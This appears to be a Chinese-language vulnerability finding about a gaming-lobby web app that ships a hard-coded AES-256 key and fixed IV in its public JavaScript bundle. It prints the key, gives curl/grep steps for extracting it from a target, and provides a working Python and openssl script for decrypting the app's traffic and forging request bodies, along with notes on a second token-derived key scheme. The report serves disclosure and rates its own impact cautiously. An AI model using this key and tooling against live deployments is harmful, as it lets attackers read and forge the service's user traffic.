# WG-lobby 系大厅 SPA 入口 chunk 硬编码 AES-256 默认通道密钥 + 固定 IV

## 1. 前置条件
- 目标为 WG-lobby / lobby-web 系大厅（Vite 分包，`/assets/theme-0/chunk-closure-startup.<hash>.js`，构建器 rolldown "chunk-closure"，前端用 CryptoJS `pE.AES`）。
- 无需账号 / Cookie / Token，只用公开静态资源。
- 本环境直连 443 常被 TLS EOF / RST（本例根壳与 `/hall/version_v2.json` 直连均 EOF），走平台出口代理，或回放平台 mitmproxy 已抓流量。
- python3（pycryptodome 或 cryptography 任一）即可，全程离线。

## 2. 暴露点（原文形态）
入口 chunk 内（一行压缩代码，节选）：

```js
r=(e,t)=>{let n=pE.enc.Utf8.parse(t||CU),
            r=typeof e==`string`?e:JSON.stringify(e),
            i=pE.enc.Utf8.parse(`0000000000000000`);
          return pE.AES.encrypt(r,n,{iv:i,mode:pE.mode.CBC,padding:pE.pad.Pkcs7}).toString()},
i=(e,t)=>{let n=pE.enc.Utf8.parse(t||CU),
            r=pE.enc.Utf8.parse(`0000000000000000`);
          return pE.AES.decrypt(e,n,{iv:r,mode:pE.mode.CBC,padding:pE.pad.Pkcs7}).toString(pE.enc.Utf8)};
return{isEncryptEnabled:n,secretKey:CU,encryptData:r,decryptData:i,decryptToObject:(e,t)=>{...}}
...
CU=`k$P9m*N2s&V5x!R8z#L4j@F7b^W1t+Q0`
```

- `CU` 32 个 ASCII 字符 → **AES-256**；IV 是 16 个字符 `"0"`（ASCII，不是 16 个 0x00 字节）；模式 CBC + PKCS7；`CryptoJS.toString()` 默认输出 base64。
- `t||CU` 说明调用方可传入自定义 key；不传时回落到硬编码的 `CU`——这就是可公开提取的默认通道密钥。
- 同 chunk 还含 `isEncryptEnabled` 的判据：从嵌套 URL 的 query 里取 `encryptType=aes`（`decodeURIComponent(e).split('?')[1]` → `URLSearchParams.get('encryptType')==='aes'`），可用来判断某次跳转是否启用加密。

> 同 chunk 另见第三方 Sentry dsn 与会话标识之类常量，与本条无关，不入正文。

## 3. 定位与提取

```bash
T=https://<TARGET>
curl -sS --http1.1 -A "$ARTEX_UA" ${HTTPS_PROXY:+-x "$HTTPS_PROXY"} "$T/" -o root.html
grep -oE '/assets/theme-0/chunk-closure-startup\.[A-Za-z0-9_-]+\.js' root.html
# 取到路径后下载（hash 每次构建都变，不要写死）
curl -sS --http1.1 -A "$ARTEX_UA" ${HTTPS_PROXY:+-x "$HTTPS_PROXY"} "$T/assets/theme-0/chunk-closure-startup.<hash>.js" -o startup.js

grep -o 'secretKey:[A-Za-z0-9_$]*' startup.js     # secretKey:CU
grep -o 'CU=`[^`]*`' startup.js                  # CU=`...`
grep -o 'pE.enc.Utf8.parse([^)]*)' startup.js    # (t||CU) 与 ('0000000000000000')
```

判据：`HTTP 200` 且 chunk 体积约 1.5MB（本例 1,586,593B）；三处 grep 均命中即成立。

## 4. 加解密脚本（与 CryptoJS 等价）

```python
#!/usr/bin/env python3
# 用法: python3 wg_lobby_channel_key.py dec '<base64>'
#       python3 wg_lobby_channel_key.py enc '{"k":"v"}'
import base64, sys

KEY = b"k$P9m*N2s&V5x!R8z#L4j@F7b^W1t+Q0"   # CU，32B → AES-256；以现役 chunk 现取为准
IV  = b"0000000000000000"                    # ASCII '0' × 16

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad, unpad
    def _enc(pt):
        return AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(pt, 16))
    def _dec(ct):
        return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16)
except ImportError:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding
    def _enc(pt):
        p = padding.PKCS7(128).padder(); d = p.update(pt) + p.finalize()
        e = Cipher(algorithms.AES(KEY), modes.CBC(IV)).encryptor()
        return e.update(d) + e.finalize()
    def _dec(ct):
        d = Cipher(algorithms.AES(KEY), modes.CBC(IV)).decryptor()
        raw = d.update(ct) + d.finalize()
        u = padding.PKCS7(128).unpadder(); return u.update(raw) + u.finalize()

if __name__ == "__main__":
    mode, arg = sys.argv[1], sys.argv[2]
    if mode == "dec":
        print(_dec(base64.b64decode(arg)).decode("utf-8", "replace"))
    else:
        print(base64.b64encode(_enc(arg.encode())).decode())
```

自检（离线，不碰目标）：

```bash
python3 wg_lobby_channel_key.py enc '{"code":1,"demo":"中文"}'
# → CNdF7jDZVj4fCF7MlQCJMHD7A0BhxKclUnobkiHYw+o=
python3 wg_lobby_channel_key.py dec 'CNdF7jDZVj4fCF7MlQCJMHD7A0BhxKclUnobkiHYw+o='
# → {"code":1,"demo":"中文"}
```

纯 openssl 等价（无 python 依赖）：

```bash
K=$(printf '%s' 'k$P9m*N2s&V5x!R8z#L4j@F7b^W1t+Q0' | xxd -p)
IV=$(printf '%s' '0000000000000000' | xxd -p)   # 30303030... ×4
openssl enc -d -aes-256-cbc -K "$K" -iv "$IV" -base64 -A -in cipher.b64
```

## 5. 判据：服务端到底用没用这条默认通道
1. 抓一条业务请求/响应，body 为**纯 base64**（不以 `{` 开头）。
2. 用 CU 解 → 合法 JSON = 默认通道在线上生效（实锤）；padding error = 这条不是 CU 通道。
3. 若 CU 失败、而 `md5(token + md5hex(token))[2:18]`（16 字符 → AES-128）+ IV `5421698523412578` 能解，那是 WG-lobby `/hall` 网关的 **chipher 信封**（按 token 派生），与本条不是同一把钥匙，别混写、别据此宣称本 key 解开了业务数据。

## 6. 常见失败原因
- **grep 不到**：chunk hash 变了 / 被拆进字符串表 / 混淆。用 `secretKey:`、`0000000000000000`、`pE.enc.Utf8.parse` 三处交叉定位；必要时先做 `\xNN` 逃逸还原。
- **bad decrypt / padding error**：模式写成 ECB、IV 写成 16 个 0x00、或 key 取错（16 字符说明是另一套 AES-128 模板）。
- **取不到 chunk（TLS EOF / RST）**：先换出口（平台代理、`--http1.1`、重试 1–2 次），或回放平台已抓流量；直连失败不能当「文件不存在」。
- **以为 1.5MB 是压缩包**：它是明文 JS，可直接 grep。

## 7. 影响边界（如实定级）
- 前端硬编码对称密钥随 JS 公开下发，本身就是「公开常量」，单独的 `info-leak` 定 medium。
- 实际价值：(a) 打破「前端加密=保密」的假设，可离线解默认通道的数据、按同格式伪造请求体；(b) 与 `/hall/api/**` 匿名可读面（预渲染快照、匿名配置）叠加，扩大可读数据面。
- 本条**未**观察到线上接口返回 CU 加密密文，因此「服务端采信默认通道」属潜在；不要写成「可改余额/可提现」。
